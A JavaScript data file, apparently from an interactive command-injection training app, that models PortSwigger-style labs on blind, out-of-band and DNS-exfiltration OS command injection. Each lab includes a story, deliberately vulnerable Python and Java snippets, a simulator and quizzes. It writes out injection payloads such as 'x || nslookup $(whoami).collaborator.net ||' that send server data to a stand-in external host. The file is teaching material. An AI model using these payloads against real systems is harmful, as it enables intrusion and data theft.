                output: 'HTTP/1.1 200 OK\n\n{\n  "status": "Feedback received"\n}',
                activeLines: [1, 2, 4, 6, 7]
            });
        },
        quizPool: [
            {
                question: 'What does the ">" symbol instruct /bin/sh to do in "whoami > /var/www/images/output.txt"?',
                options: [
                    'Redirect stdout into the specified file instead of discarding or printing it to the terminal',
                    'Compare the lengths of two folder names mathematically',
                    'Elevate the shell process to root permissions'
                ],
                correctIndex: 0,
                explanation: 'Correct! ">" writes standard output directly into the target file (creating or overwriting it).'
            },
            {
                question: 'Why is redirecting to /tmp/output.txt usually unhelpful compared to /var/www/images/output.txt?',
                options: [
                    'Because /tmp/ is private to the server, whereas /var/www/images/ is served publicly via /image?filename=',
                    'Because Linux forbids writing text files inside /tmp/',
                    'Because ">" only works inside directories named images'
                ],
                correctIndex: 0,
                explanation: 'Correct! Writing into a web-served folder lets you retrieve your command output through an ordinary GET request.'
            },
            {
                question: 'What OS permission must the web server account (e.g. www-data / peter-lab) have on /var/www/images/ for this technique to work?',
                options: [
                    'Write (w) permission on that directory',
                    'Read-only (r) permission',
                    'Root user ownership'
                ],
                correctIndex: 0,
                explanation: 'Correct! Creating new files inside /var/www/images/ requires OS write permission on the folder.'
            },
            {
                question: 'How does ">>" differ from ">" in shell output redirection?',
                options: [
                    '">>" appends new output to the end of a file, while ">" overwrites the file\'s contents',
                    '">>" sends the output over DNS packets',
                    '">>" runs the command twice automatically'
                ],
                correctIndex: 0,
                explanation: 'Correct! Single ">" overwrites a file from scratch, whereas ">>" appends lines to the end.'
            },
            {
                question: 'Beyond fixing the shell call itself, what server hardening stops attackers from dropping readable/executable files into static folders?',
                options: [
                    'Mount static asset folders read-only for the web app user and disable script execution in upload directories',
                    'Rename output.txt to photo.png',
                    'Change POST requests into GET requests'
                ],
                correctIndex: 0,
                explanation: 'Correct! Making asset folders read-only and non-executable limits filesystem abuse even if a bug exists elsewhere.'
            }
        ]
    },

    {
        id: 'lab-4',
        number: '04',
        level: 'PRACTITIONER',
        title: 'Blind OS command injection with out-of-band interaction',
        wsaUrl: 'https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band',
        httpMethod: 'POST',
        endpointPrefix: '/feedback/submit?email=',
        filterBadge: 'OAST / DNS',
        telemetryMode: 'dns-listener',
        roadmapBadge: 'NETWORK SIGNAL',
        roadmapSummary: 'When nothing comes back on the screen or in local files, make the server reach out to you.',
        backendFile: 'asynchronous_notifier.py',
        storyChapter: 'Chapter 4: Calling Home Over DNS',
        storyTitle: 'Async Worker & Read-Only Web Root',
        objective: 'Overcome the read-only folder and async background worker by forcing the server to trigger an outbound DNS lookup ("nslookup collaborator.net").',
        sandboxGoal: 'Trigger a DNS lookup to collaborator.net',
        storyBridge: 'Whoa—security ops stepped in after Lab 3! They locked /var/www/images/ as strictly READ-ONLY so nothing can be written there, AND they moved the feedback mailer into a background queue that replies in 5 milliseconds no matter what happens in the background. They\'re celebrating right now, thinking the fortress is airtight! But look closely: the server can still talk to the internet! If we tell it to look up a domain name we control using "nslookup", our Collaborator listener will catch the outbound DNS knock!',
        defenderReaction: 'Dev Log: "Web root is read-only AND the mailer runs asynchronously in the background. Zero output, zero file writes, zero timing leaks. Unhackable!"',
        companionDialogue: {
            briefing: 'File writes fail with Read-Only errors and the worker runs asynchronously! Use "nslookup" with a Collaborator domain (e.g. x || nslookup collaborator.net ||) to force an outbound DNS knock!',
            solved: 'BINGO! Our Collaborator DNS monitor just lit up with an inbound A-record query from the target server! Even completely blind and async, it called right back to us!',
            blocked: 'Wait—writing to /var/www/images/ fails in the background (Read-only file system), and background delays won\'t slow the HTTP response! Trigger an external DNS lookup with "nslookup <domain>" instead.'
        },
        vulnerabilitySummary: 'The feedback worker runs asynchronously with no HTTP output and a read-only web directory, defeating both time delays and file redirection. However, because the server can resolve external domain names, injecting nslookup forces an out-of-band DNS query to an attacker-controlled Collaborator server.',
        labAnalogy: 'You slip a note into a locked drop-box with no return slot and no bulletin board: "When you read this, dial my phone number and let it ring once." Even without seeing inside, your ringing phone proves someone read the note.',
        bullets: [
            'The command runs asynchronously (in the background), so time delays never slow down the HTTP response.',
            'The <code>/var/www/images/</code> folder is now mounted strictly read-only (<code>EROFS</code>), so <code>&gt;</code> file redirection fails.',
            'Using <strong>OAST</strong> (Out-of-Band Application Security Testing—triggering an external server like PortSwigger\'s <strong>Collaborator</strong>), <code>nslookup [domain]</code> makes the server send a <strong>DNS</strong> lookup (internet domain phonebook, port UDP 53), which often slips through firewalls that block direct web traffic.'
        ],
        hint: 'Chain x || nslookup collaborator.net || in the email parameter so the server performs an outbound DNS lookup.',
        probes: [
            { label: 'user@example.com', value: 'user@example.com' },
            { label: 'x || whoami > /var/www/images/out.txt || (read-only)', value: 'x || whoami > /var/www/images/out.txt ||' },
            { label: 'x || ping -c 10 127.0.0.1 || (async)', value: 'x || ping -c 10 127.0.0.1 ||' },
            { label: '⚡ x || nslookup collaborator.net ||', value: 'x || nslookup collaborator.net ||', isExploit: true }
        ],
        codeLines: [
            { num: 1, code: 'def submit_feedback(name, email, message):', active: true },
            { num: 2, code: '    # Hardened after Lab 3: /var/www/images is read-only; runs async in background', active: false, comment: true },
            { num: 3, code: '    task = f"mail -s \'Feedback\' -r {email} feedback@corp.local < /tmp/msg"', active: true },
            { num: 4, code: '    # Background thread still invokes /bin/sh and has outbound DNS access', active: false, comment: true },
            { num: 5, code: '    threading.Thread(target=os.system, args=(task,)).start()', active: true },
            { num: 6, code: '    return {"status": "Feedback submitted successfully"}', active: true }
        ],
        simulate: (rawInput) => {
            const joined = `mail -s 'Feedback' -r ${rawInput} feedback@corp.local < /tmp/msg`;
            const { isAndAborted, hasEffectiveChainer } = analyzeFeedbackChain(rawInput);

            if (isAndAborted) {
                return buildAndAbortedResult(rawInput, joined, [1, 3, 5, 6], { latencyMs: 4, jsonStatus: 'Feedback submitted successfully' });
            }

            if (hasEffectiveChainer && />{1,2}\s*\/var\/www\//.test(rawInput)) {
                const errStr = 'sh: 1: cannot create /var/www/images/...: Read-only file system (EROFS)';
                return buildFeedbackResult({
                    steps: [
                        { label: '1. Injected Input', value: rawInput, highlight: true },
                        { label: '2. HTTP Worker', value: 'Replied 200 OK immediately (4 ms async)', status: 'neutral' },
                        { label: '3. Background Thread', value: errStr, status: 'neutral' },
                        { label: '4. Collaborator Status', value: 'No outbound DNS queries logged' }
                    ],
                    filterSummary: 'ASYNC WORKER: EROFS READ-ONLY',
                    joinedPath: joined,
                    output: 'HTTP/1.1 200 OK (4 ms async)\n\n{\n  "status": "Feedback submitted successfully"\n}',
                    activeLines: [1, 3, 5, 6],
                    companionMood: 'blocked',
                    extra: { readOnlyError: errStr, latencyMs: 4 }
                });
            }

            const oastMatch = hasEffectiveChainer
                ? rawInput.match(/(?:nslookup|dig|host)\s+([a-zA-Z0-9.-]+)|curl\s+(?:https?:\/\/)?([a-zA-Z0-9.-]+)/)
                : null;
            const domain = oastMatch ? (oastMatch[1] || oastMatch[2]) : null;

            if (domain) {
                return buildFeedbackResult({
                    steps: [
                        { label: '1. Injected Input', value: rawInput, highlight: true },
                        { label: '2. HTTP Worker', value: 'Replied 200 OK immediately (4 ms async)', status: 'neutral' },
                        { label: '3. Outbound DNS (UDP:53)', value: `Background worker resolved "${domain}"`, status: 'bypassed' },
                        { label: '4. Collaborator Interaction', value: `DNS A-Record Query Received for ${domain}`, isTarget: true }
                    ],
                    filterSummary: 'OAST DNS RECEIVED',
                    joinedPath: joined,
                    isTarget: true,
                    output: `HTTP/1.1 200 OK (4 ms async)\n\n{\n  "status": "Feedback submitted successfully"\n}\n\n[Collaborator Monitor]\nDNS A-Record Query Received for ${domain} from 192.168.4.22`,
                    activeLines: [1, 3, 5, 6],
                    extra: { oastDomain: domain, latencyMs: 4 }
                });
            }

            if (hasEffectiveChainer && /\b(ping|sleep)\b/.test(rawInput)) {
                return buildFeedbackResult({
                    steps: [
                        { label: '1. Injected Input', value: rawInput, highlight: true },
                        { label: '2. HTTP Worker', value: 'Replied 200 OK immediately (4 ms) before thread finished', status: 'neutral' },
                        { label: '3. Background Thread', value: 'Thread paused silently in background — hidden from client', status: 'neutral' },
                        { label: '4. Collaborator Status', value: 'No outbound DNS queries logged' }
                    ],
                    filterSummary: 'ASYNC HIDES DELAY',
                    joinedPath: joined,
                    output: 'HTTP/1.1 200 OK (4 ms async)\n\n{\n  "status": "Feedback submitted successfully"\n}',
                    activeLines: [1, 3, 5, 6],
                    companionMood: 'blocked',
                    extra: { latencyMs: 4 }
                });
            }

            return buildFeedbackResult({
                steps: [
                    { label: '1. Injected Input', value: rawInput },
                    { label: '2. HTTP Worker', value: 'Replied 200 OK immediately (4 ms async)', status: 'neutral' },
                    { label: '3. Background Thread', value: 'Standard async email queued', status: 'neutral' },
                    { label: '4. Collaborator Status', value: 'No interactions logged' }
                ],
                filterSummary: 'NO OAST SIGNAL',
                joinedPath: joined,
                output: 'HTTP/1.1 200 OK (4 ms async)\n\n{\n  "status": "Feedback submitted successfully"\n}',
                activeLines: [1, 3, 5, 6],
                extra: { latencyMs: 4 }
            });
        },
        quizPool: [
            {
                question: 'Why did time-delay payloads stop working reliably when developers moved os.system(task) into a background thread?',
                options: [
                    'Because the web server returns 200 OK immediately before the background thread finishes, hiding any delay',
                    'Because Python background threads disable the ping binary',
                    'Because threads automatically strip semicolons and pipes'
                ],
                correctIndex: 0,
                explanation: 'Correct! Asynchronous execution decouples the HTTP response timer from how long the shell command takes.'
            },
            {
                question: 'What does Out-of-Band (OAST) testing mean in this lab?',
                options: [
                    'Forcing the vulnerable server to send an external network signal (like DNS) to a listener you control',
                    'Testing an application offline without an internet connection',
                    'Injecting payloads over a local Bluetooth connection'
                ],
                correctIndex: 0,
                explanation: 'Correct! OAST uses a separate network channel to prove execution when nothing returns over HTTP.'
            },
            {
                question: 'Why do security testers prefer DNS (nslookup) over HTTP (curl) for initial out-of-band detection?',
                options: [
                    'Corporate firewalls often block direct outbound web traffic from app servers, while still allowing DNS queries',
                    'DNS packets can transfer unlimited megabytes of files unencoded',
                    'DNS lookups can never be filtered by any firewall'
                ],
                correctIndex: 0,
                explanation: 'Correct! Backend servers usually route outbound UDP 53 DNS lookups through internal resolvers even when web egress is blocked.'
            },
            {
                question: 'What role does Burp Collaborator play during OAST testing?',
                options: [
                    'It provides unique subdomains and logs any incoming DNS or HTTP requests sent by the target server',
                    'It compiles Python backend source code remotely',
                    'It brute-forces administrative SSH credentials'
                ],
                correctIndex: 0,
                explanation: 'Correct! Burp Collaborator acts as your external monitor capturing any out-of-band interactions.'
            },
            {
                question: 'Which network-level defense reduces the risk of OAST command injection?',
                options: [
                    'Strict egress firewall rules blocking unauthorized outbound DNS and HTTP connections from app servers',
                    'Increasing total RAM on the web server',
                    'Disabling HTTP GET requests on public endpoints'
                ],
                correctIndex: 0,
                explanation: 'Correct! Egress network restrictions prevent compromised backend processes from phoning out to external servers.'
            }
        ]
    },

    {
        id: 'lab-5',
        number: '05',
        level: 'PRACTITIONER',
        title: 'Blind OS command injection with out-of-band data exfiltration',
        wsaUrl: 'https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band-data-exfiltration',
        httpMethod: 'POST',
        endpointPrefix: '/feedback/submit?email=',
        filterBadge: 'DATA EXFIL',
        telemetryMode: 'dns-exfil',
        roadmapBadge: 'DATA RECOVERY',
        roadmapSummary: 'Turn a silent external signal into a stealthy channel that carries secret data back.',
        backendFile: 'notification_gateway.java',
        storyChapter: 'Chapter 5: Smuggling Secrets Inside a Domain Name',
        storyTitle: 'Out-of-Band Exfiltration via Command Substitution',
        objective: 'Exfiltrate blind command output over DNS by embedding "$(whoami)" command substitution as a subdomain prefix in an nslookup query.',
        sandboxGoal: 'Leak the whoami result through a DNS lookup',
        storyBridge: 'Okay, in Lab 4 our Collaborator rang like a doorbell—we proved the server obeyed us, which is huge! The devs saw a stray lookup in their logs and shrugged: "So what? They triggered a static DNS ping, they still don\'t know anything about our server or whoami!" Let\'s wipe that grin off their faces! Shells have a trick called Command Substitution: anything inside $(...) runs FIRST, and its answer gets glued straight into the outer command. Watch what happens when we put $(whoami) right in front of our Collaborator domain!',
        defenderReaction: 'Dev Log: "Fine, an attacker made the server do a static DNS lookup. Big deal—they still can\'t read a single word of output from our server!"',
        companionDialogue: {
            briefing: 'A plain "nslookup collaborator.net" only tells us the server is alive. Wrap "whoami" inside $(...) as a subdomain prefix: "x || nslookup $(whoami).collaborator.net ||"!',
            solved: 'MASTERPIECE! Look at the Collaborator DNS log: "peter-exfil.collaborator.net"! The shell ran whoami first and mailed the secret username straight to us inside the DNS request!',
            blocked: 'Wait—a static lookup only confirms execution without stealing data! Embed "$(whoami)" (or backticks) as the subdomain prefix before your collaborator domain.'
        },
        vulnerabilitySummary: 'Command substitution ($(...) or backticks) tells the shell to run an inner command first and splice its stdout into the outer command. Injecting nslookup $(whoami).collaborator.net causes the server to query a dynamically named subdomain containing the current username, exfiltrating blind command output over DNS.',
        labAnalogy: 'Instead of telling someone "Call my phone and hang up", you say: "Read the secret name on your ID badge, and ask the operator to connect you to [SecretName].my-company.com"—the phone bill logs the exact secret name!',
        bullets: [
            'A static <code>nslookup</code> proves code execution, but cannot return command output like the server username.',
            'In POSIX shells, <code>$(command)</code> runs the inner command first and pastes its output straight into the outer command.',
            'Embedding <code>$(whoami)</code> as a subdomain (<code>nslookup $(whoami).collaborator.net</code>) carries single-line output cleanly over DNS (since DNS names forbid spaces/newlines and cap each label at 63 characters).'
        ],
        hint: 'Use command substitution inside the subdomain: x || nslookup $(whoami).collaborator.net ||',
        probes: [
            { label: 'user@example.com', value: 'user@example.com' },
            { label: 'x || nslookup collaborator.net || (no data)', value: 'x || nslookup collaborator.net ||' },
            { label: '⚡ x || nslookup $(whoami).collaborator.net ||', value: 'x || nslookup $(whoami).collaborator.net ||', isExploit: true }
        ],
        codeLines: [
            { num: 1, code: 'public void handleFeedback(String email, String message) {', active: true },
            { num: 2, code: '    // DANGER: Passing "-c" tells /bin/sh to run Element 2 as a shell string (enables $(...))', active: false, comment: true },
            { num: 3, code: '    String[] cmd = {"/bin/sh", "-c", "mail -s \'Alert\' -r " + email + " feedback@corp.local < /tmp/msg"};', active: true },
            { num: 4, code: '    // Subshell evaluates $(whoami) BEFORE nslookup sends the DNS packet', active: false, comment: true },
            { num: 5, code: '    Process p = Runtime.getRuntime().exec(cmd);', active: true },
            { num: 6, code: '}', active: true }
        ],
        simulate: (rawInput) => {
            const joined = `mail -s 'Alert' -r ${rawInput} feedback@corp.local < /tmp/msg`;
            const { isAndAborted, hasEffectiveChainer } = analyzeFeedbackChain(rawInput);

            if (isAndAborted) {
                return buildAndAbortedResult(rawInput, joined, [1, 3, 5, 6], { latencyMs: 5, jsonStatus: 'Feedback queued' });
            }

            const exfilMatch = hasEffectiveChainer
                ? rawInput.match(/\b(?:nslookup|dig|host)\s+[^\s]*?(?:\$\(\s*whoami\s*\)|`\s*whoami\s*`)\.([a-zA-Z0-9.-]+)/)
                : null;

            if (exfilMatch) {
                const domainSuffix = exfilMatch[1];
                const resolvedDomain = `peter-exfil.${domainSuffix}`;
                return buildFeedbackResult({
                    steps: [
                        { label: '1. Injected Input', value: rawInput, highlight: true },
                        { label: '2. Subshell Pre-Eval', value: '$(whoami) evaluated first -> "peter-exfil"', status: 'bypassed' },
                        { label: '3. Resulting Command', value: `nslookup ${resolvedDomain}`, highlight: true },
                        { label: '4. Data Exfiltrated (DNS)', value: `${resolvedDomain} -> peter-exfil`, isTarget: true }
                    ],
                    filterSummary: 'DATA EXFILTRATED',
                    joinedPath: joined,
                    isTarget: true,
                    output: `HTTP/1.1 200 OK\n\n{\n  "status": "Feedback queued"\n}\n\n[Collaborator DNS Log]\nQuery type: A\nDomain: ${resolvedDomain}\nExfiltrated Data: peter-exfil`,
                    activeLines: [1, 3, 5, 6],
                    extra: { exfiltratedValue: 'peter-exfil', oastDomain: resolvedDomain }
                });
            }

            const staticLookup = hasEffectiveChainer
                ? rawInput.match(/\b(?:nslookup|dig|host)\s+([a-zA-Z0-9.-]+)/)
                : null;

            if (staticLookup) {
                const domain = staticLookup[1];
                return buildFeedbackResult({
                    steps: [
                        { label: '1. Injected Input', value: rawInput, highlight: true },
                        { label: '2. Subshell Pre-Eval', value: 'No $(whoami) substitution inside domain', status: 'neutral' },
                        { label: '3. Resulting Command', value: `nslookup ${domain}` },
                        { label: '4. Collaborator Log', value: `${domain} (No secret output embedded)` }
                    ],
                    filterSummary: 'STATIC OAST ONLY (NO DATA)',
                    joinedPath: joined,
                    output: `HTTP/1.1 200 OK\n\n{\n  "status": "Feedback queued"\n}\n\n[Collaborator DNS Log]\nDomain: ${domain}\nNote: Server knocked, but no command output was captured.`,
                    activeLines: [1, 3, 5, 6],
                    companionMood: 'blocked',
                    extra: { oastDomain: domain }
                });
            }

            return buildFeedbackResult({
                steps: [
                    { label: '1. Injected Input', value: rawInput },
                    { label: '2. Subshell Pre-Eval', value: 'No command substitution detected', status: 'neutral' },
                    { label: '3. Shell Execution', value: 'Standard mail delivery queued', status: 'neutral' },
                    { label: '4. Exfiltration Status', value: 'No data exfiltrated' }
                ],
                filterSummary: 'NO EXFILTRATION',
                joinedPath: joined,
                output: 'HTTP/1.1 200 OK\n\n{\n  "status": "Feedback queued"\n}',
                activeLines: [1, 3, 5, 6]
            });
        },
        quizPool: [
            {
                question: 'In "nslookup $(whoami).collaborator.net", in what order does /bin/sh evaluate the pieces?',
                options: [
                    'It runs whoami in a subshell first, pastes its output into the domain string, and then executes nslookup',
                    'It executes nslookup first and ignores $(whoami)',
                    'It transmits the literal characters "$(whoami)" to the DNS server'
                ],
                correctIndex: 0,
                explanation: 'Correct! Command substitution evaluates inner commands before invoking the outer command.'
            },
            {
                question: 'Why is the exfiltrated output placed at the beginning ([data].collaborator.net) instead of the end?',
                options: [
                    'Because your Collaborator acts as the authoritative DNS server for collaborator.net and logs every subdomain query (*.collaborator.net)',
                    'Because DNS domain names cannot begin with letters',
                    'Because top-level domains (.com/.net) can be overwritten per request'
                ],
                correctIndex: 0,
                explanation: 'Correct! Your authoritative nameserver captures the entire queried subdomain label sent by the victim.'
            },
            {
                question: 'Notice the Java code used String[] cmd = {"/bin/sh", "-c", "mail ..." + email + " ..."}. Why did passing an array still remain vulnerable here?',
                options: [
                    'Because Element 0 explicitly launched "/bin/sh -c", which parses Element 2 as a full shell command string',
                    'Because Java String arrays are always concatenated into strings by the JVM',
                    'Because the mail binary inspects Java arrays'
                ],
                correctIndex: 0,
                explanation: 'Correct! Arrays only prevent shell injection when invoking the target executable directly without /bin/sh -c.'
            },
            {
                question: 'What happens if you try to exfiltrate a multi-line file with spaces directly inside a DNS subdomain?',
                options: [
                    'DNS labels reject spaces/newlines and cap each label at 63 characters, so output must be encoded or kept single-line',
                    'DNS automatically zips multi-line files into an archive',
                    'Web browsers translate newlines into spaces'
                ],
                correctIndex: 0,
                explanation: 'Correct! Strict DNS label rules require encoding (e.g., base64 or hex) for whitespace or multi-line content.'
            },
            {
                question: 'What single code change fixes Lab 05 completely in Java?',
                options: [
                    'Invoke the mailer directly via ProcessBuilder with separate argument strings and NO "/bin/sh", "-c" (or use a native Java mail library)',
                    'Block the specific word "whoami"',
                    'Move /tmp/msg into the /var/ directory'
                ],
                correctIndex: 0,
                explanation: 'Correct! Removing /bin/sh -c or avoiding external CLI tools altogether eliminates command injection.'
            }
        ]
    }
];
